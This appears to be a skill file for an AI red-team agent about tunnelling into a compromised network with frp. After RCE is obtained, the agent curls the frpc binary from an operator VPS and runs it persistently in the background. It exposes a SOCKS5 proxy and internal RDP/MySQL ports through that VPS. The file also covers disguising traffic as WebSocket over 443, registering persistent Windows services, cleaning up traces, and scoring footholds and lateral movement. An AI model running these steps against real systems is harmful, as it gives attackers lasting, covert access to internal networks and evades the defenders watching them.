---
name: frp-tunnel
description: frp internal-network penetration: run frps on your own VPS and frpc on the target for a stable socks5 and port mappings
whenToUse: Command execution/RCE already obtained and the target can egress; when you need a long-term stable tunnel or want to map an internal port for the user to reach directly
role: internal
enabled: true
---

# frp (internal network penetration, the steadiest long-term tunnel)

> **Load the VPS configuration first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from the local configuration,
> written to `$DSH_HOME/.env` by `bash $DSH_HOME/redteam/setup.sh` on first run. Source it once before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it was never configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

`frp` is **the most stable and most common** penetration approach: run `frps` (server) on the VPS and `frpc` (client) on the target,
mapping out an internal socks5 or any port. Compared with suo5/chisel it is **built for long-term stable operation** (auto-reconnect, multiplexing, TLS),
which suits an internal channel that stays up **long term** after you get in.

**Division of labor**: WebShell available → `suo5-tunnel`; only command execution and you need quick internal access → `chisel-tunnel`;
**long-term stability + handing the port directly to the user** → this skill.

## Local binaries

| File | Path | Purpose |
| --- | --- | --- |
| frps | `$DSH_HOME/redteam/toolkit/frp/frps` | Server on the VPS |
| frpc | `$DSH_HOME/redteam/toolkit/frp/frpc` | Client on the target |

Both are already synced to the VPS payload directory `http://$REDTEAM_VPS_HOST:9100/`. The VPS also has a sample `frps` configuration.

## 1. VPS side: start frps (do this first)

```bash
# 1) upload and prepare (local → VPS)
scp -i $DSH_HOME/redteam/toolkit/vps/id_rsa \
    $DSH_HOME/redteam/toolkit/frp/frps $VPS_USER@$REDTEAM_VPS_HOST:/root/frps

# 2) write the configuration (on the VPS)
cat > /root/frps.toml <<'EOF'
bindPort = 7000                 # frpc connection port
auth.method = "token"
auth.token = "<random strong token>"   # required: anything public must have a token, otherwise bots find it and use it for free

# optional: vhostHTTPPort / vhostHTTPSPort for HTTP-type penetration
EOF

# 3) run it inside tmux (must survive an SSH disconnect)
tmux new -s frps
/root/frps -c /root/frps.toml
```

**VPS security group must allow**: `7000` (the frpc connection port) + the ports mapped out later (e.g. `1080`, `13389`).

## 2. Target side: run frpc

```bash
# 1) pull the binary (through an existing command execution point)
curl -s http://$REDTEAM_VPS_HOST:9100/frpc -o /tmp/frpc && chmod +x /tmp/frpc

# 2) write the configuration
cat > /tmp/frpc.toml <<'EOF'
serverAddr = "$REDTEAM_VPS_HOST"
serverPort = 7000
auth.method = "token"
auth.token = "<the same token as frps>"

# 1) internal SOCKS5 (most useful: the whole internal network becomes reachable)
[[proxies]]
name = "socks5"
type = "tcp"
remotePort = 1080
[proxies.plugin]
type = "socks5"

# 2) specific port mapping (e.g. internal RDP → VPS 13389)
# [[proxies]]
# name = "rdp"
# type = "tcp"
# localIP = "10.0.0.5"
# localPort = 3389
# remotePort = 13389

# 3) optional: HTTP type (pair with frps's vhostHTTPPort when egress is limited to 80/443)
# [[proxies]]
# name = "web"
# type = "tcp"
# localIP = "10.0.0.6"
# localPort = 8080
# remotePort = 18080
EOF

# 3) run persistently in the background (nohup + reconnect on disconnect)
nohup /tmp/frpc -c /tmp/frpc.toml > /tmp/frpc.log 2>&1 &
# Windows target: frpc.exe -c C:\Windows\Temp\frpc.toml (can register a persistent service with sc create)
```

## 3. Using the tunnel from this machine

```bash
# SOCKS5 mode: VPS:1080 is the entry into the internal network
proxychains4 -f runs/proxychains-1080.conf curl -s http://10.0.0.5/
# put this line in the config: socks5 $REDTEAM_VPS_HOST 1080
# ⛔ do not change /etc/proxychains4.conf; point -f at a temporary config under runs/

# Port-mapping mode: connect straight to the VPS port
rdesktop $REDTEAM_VPS_HOST:13389
mysql -h $REDTEAM_VPS_HOST -P 13306 -u root -p
```

## 4. Variants when egress is restricted

| Limitation | Handling |
| --- | --- |
| Only 80/443 outbound | frps `bindPort = 443` (or run the HTTP type on 80 first) and change the port in frpc to match |
| TLS middleboxes intercept | frp has `transport.tls.enable = true` built in (on by default); if needed use `transport.protocol = "kcp"` or `websocket` |
| The target cannot egress at all | frp is not usable → go the WebShell-side tunnel route (`suo5-tunnel`) |
| Need to look like normal traffic | `transport.protocol = "websocket"` + `transport.tls.enable = true` (over 443 it looks like ordinary WebSocket traffic) |

## 5. Persistence and discipline

1. **Must run inside tmux (server) / nohup (client)**, otherwise the tunnel dies the moment the session drops.
2. **The server must set `auth.token`**: port 7000 on a public VPS gets scanned by the whole internet; without a token you are handing the internal network to anyone.
3. **Do not reuse tokens**: generate a fresh random token for each drill; when done run `pkill frps` / `pkill frpc` to shut down promptly.
4. **Mind the landing traces on the target**: put binaries and configs in `/tmp` and clean up afterwards; on Windows use the `Temp` directory.
5. Work directly on the target the user gave; if the user adds scope (a given C-segment, a given domain), follow the addition.

## 6. Output and persistence (mandatory)

1. **Register the tunnel with `redteam_tunnel_add`**, filling in every field:
   - `kind`: `frp`;
   - `listen`: the address the user actually uses (e.g. `$REDTEAM_VPS_HOST:1080`);
   - `entry`: the target-side entry (e.g. `/tmp/frpc on 10.0.0.6 → VPS:7000`);
   - `reach`: **the subnets actually verified reachable**;
   - `entry_kind`: **`target-outbound`** (the target egresses out to our frps — the typical frp shape);
     ⛔ if the proxy only runs on your own VPS and you fill in `self-only`, it will be marked "does not count as a foothold";
   - `command`: the full frps and frpc commands plus the key configuration points (token redacted).
2. **Verify connectivity for real**: `curl --socks5-hostname $REDTEAM_VPS_HOST:1080 http://<internal target>/`; only register it as active once it works,
   then re-check with `redteam_session_check`.
3. **Scoring**: `boundary` (the tunnel reaches the internal network; evidence = "tunnel address | reachable subnets | internal targets actually reached");
   lateral movement through it → `server-host`.
4. **Deliver to the user**: give a paste-ready `socks5://$REDTEAM_VPS_HOST:1080` or mapped port, stating the address and port clearly.
5. For each key action, `redteam_chain_add` (`stage_code=boundary-logical`), with the command text in `tool` and an output summary in `result`
   (e.g. `frpc registered successfully, proxy socks5 start success`).
